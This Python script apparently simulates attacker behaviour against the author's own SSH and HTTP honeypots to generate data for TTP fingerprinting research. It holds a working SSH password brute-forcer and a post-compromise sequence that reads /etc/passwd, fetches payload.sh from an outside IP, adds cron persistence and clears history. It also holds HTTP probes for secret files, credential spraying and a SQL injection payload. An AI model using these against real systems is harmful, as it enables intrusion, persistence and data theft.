#!/usr/bin/env python3
"""
Honeypot Attack Simulation
Author: Kofi Asibey-Kitiabi
Description: Simulates realistic opportunistic attacker behaviour against
             the SSH and HTTP honeypots — credential brute forcing followed
             by a full post-compromise command sequence (recon, download,
             persistence, cover tracks) on SSH, and automated bot scanning
             plus credential harvesting attempts on HTTP. Generates the test
             data that ttp_fingerprint.py analyses.
GitHub: https://github.com/Mastertactician23/honeypot-ttp-fingerprinting
"""

import socket
import time
import argparse
import sys
import requests

try:
    import paramiko
    PARAMIKO_AVAILABLE = True
except ImportError:
    PARAMIKO_AVAILABLE = False

try:
    from colorama import Fore, Style, init
    init(autoreset=True)
    COLOUR = True
except ImportError:
    COLOUR = False

def red(t):    return Fore.RED + t + Style.RESET_ALL if COLOUR else t
def green(t):  return Fore.GREEN + t + Style.RESET_ALL if COLOUR else t
def yellow(t): return Fore.YELLOW + t + Style.RESET_ALL if COLOUR else t
def cyan(t):   return Fore.CYAN + t + Style.RESET_ALL if COLOUR else t
def bold(t):   return Style.BRIGHT + t + Style.RESET_ALL if COLOUR else t


# ──────────────────────────────────────────────
# SSH ATTACK SIMULATION
# ──────────────────────────────────────────────

def simulate_ssh_bruteforce(target, port):
    """
    SSH Scenario — Credential brute force + post-compromise sequence.
    Real-world basis: opportunistic SSH scanning bots (documented
    extensively by Shodan/Censys honeypot telemetry) try common
    username/password combinations, then on success run a near-identical
    recon → download → persistence → cover-tracks sequence — the exact
    pattern captured and analysed by projects like Cowrie's public
    threat intel feeds.
    """
    if not PARAMIKO_AVAILABLE:
        print(red("  [ERROR] paramiko not installed — "
                  "pip install paramiko --break-system-packages"))
        return

    print(bold(cyan("\n  SSH SIMULATION: Brute Force + Post-Compromise")))

    credentials = [
        ("root", "123456"), ("root", "admin"), ("admin", "admin"),
        ("root", "toor"), ("root", "P@ssw0rd123"),
    ]

    for user, pw in credentials:
        print(yellow(f"  [*] Trying {user}:{pw}..."))
        try:
            client = paramiko.SSHClient()
            client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            client.connect(target, port=port, username=user, password=pw,
                          timeout=5, banner_timeout=5, auth_timeout=5)
            print(green(f"  [+] 'Logged in' as {user}:{pw}"))

            shell = client.invoke_shell()
            time.sleep(1)
            shell.recv(4096)

            post_compromise_commands = [
                "whoami",
                "uname -a",
                "id",
                "ps aux",
                "cat /etc/passwd",
                "wget http://185.220.101.45/payload.sh",
                "chmod +x payload.sh",
                "crontab -l",
                "echo '*/5 * * * * /tmp/payload.sh' >> /etc/cron.d/sysupdate",
                "history -c",
                "exit",
            ]

            for cmd in post_compromise_commands:
                print(f"    → {cmd}")
                shell.send(cmd + "\n")
                time.sleep(0.8)
                try:
                    shell.recv(4096)
                except Exception:
                    pass

            client.close()
            print(green(f"  [+] Post-compromise sequence complete "
                        f"({len(post_compromise_commands)} commands)\n"))
            return

        except paramiko.AuthenticationException:
            continue
        except Exception as e:
            print(red(f"  [!] Connection error: {e}"))
            return


# ──────────────────────────────────────────────
# HTTP ATTACK SIMULATION
# ──────────────────────────────────────────────

def simulate_http_scanning(target, port):
    """
    HTTP Scenario — Automated bot scanning + credential harvesting attempts.
    Real-world basis: mass-scanning bots (documented in every public web
    server access log) probe a near-identical set of paths within seconds
    of a new IP appearing online — WordPress login, .env files, .git
    exposure, phpMyAdmin, generic admin panels — followed by opportunistic
    credential stuffing and injection payload testing on any login form
    they find.
    """
    base = f"http://{target}:{port}"
    print(bold(cyan("\n  HTTP SIMULATION: Bot Scanning + Credential Harvest")))

    scan_paths = [
        "/wp-login.php", "/.env", "/.git/HEAD", "/phpmyadmin/",
        "/admin", "/api/v1/users", "/config.php", "/backup.sql",
        "/swagger.json", "/api/config",
    ]

    print(yellow(f"  [*] Scanning {len(scan_paths)} common bait paths..."))
    for path in scan_paths:
        try:
            r = requests.get(base + path, timeout=5,
                            headers={"User-Agent": "python-requests/2.31 "
                                    "(compatible; scanner-bot/1.0)"})
            print(f"    → GET {path} → HTTP {r.status_code}")
        except Exception as e:
            print(red(f"    [!] {path}: {e}"))
        time.sleep(0.3)

    print(yellow("\n  [*] Attempting credential harvest on wp-login.php..."))
    creds = [("admin", "admin123"), ("admin", "password"),
            ("root", "toor")]
    for user, pw in creds:
        try:
            r = requests.post(base + "/wp-login.php",
                             data={"log": user, "pwd": pw}, timeout=5)
            print(f"    → POST wp-login.php {user}:{pw} → "
                 f"HTTP {r.status_code}")
        except Exception as e:
            print(red(f"    [!] {e}"))
        time.sleep(0.3)

    print(yellow("\n  [*] Testing generic /login for SQL injection..."))
    try:
        r = requests.post(base + "/login",
                         json={"username": "admin' OR '1'='1'--",
                              "password": "anything"}, timeout=5)
        print(f"    → POST /login SQLi payload → HTTP {r.status_code}")
    except Exception as e:
        print(red(f"    [!] {e}"))

    print(green("\n  [+] HTTP simulation complete"))


def main():
    parser = argparse.ArgumentParser(
        description="Honeypot Attack Simulation — lab use only"
    )
    parser.add_argument("--target", "-t", required=True)
    parser.add_argument("--ssh-port", type=int, default=2222)
    parser.add_argument("--http-port", type=int, default=8090)
    parser.add_argument("--mode", choices=["ssh", "http", "both"],
                        default="both")
    args = parser.parse_args()

    print("")
    print(bold(cyan("  ╔══════════════════════════════════════════════╗")))
    print(bold(cyan("  ║  HONEYPOT ATTACK SIMULATION                 ║")))
    print(bold(cyan("  ║  by Kofi Asibey-Kitiabi                     ║")))
    print(bold(cyan("  ╚══════════════════════════════════════════════╝")))
    print(f"  Target : {args.target}")
    print("")

    if args.mode in ("ssh", "both"):
        simulate_ssh_bruteforce(args.target, args.ssh_port)

    if args.mode in ("http", "both"):
        simulate_http_scanning(args.target, args.http_port)

    print(bold(cyan(f"\n{'═'*55}")))
    print(bold("  SIMULATION COMPLETE"))
    print(bold(cyan(f"{'═'*55}")))
    print(yellow("  Run ttp_fingerprint.py next to analyse captured data."))
    print("")


if __name__ == "__main__":
    main()
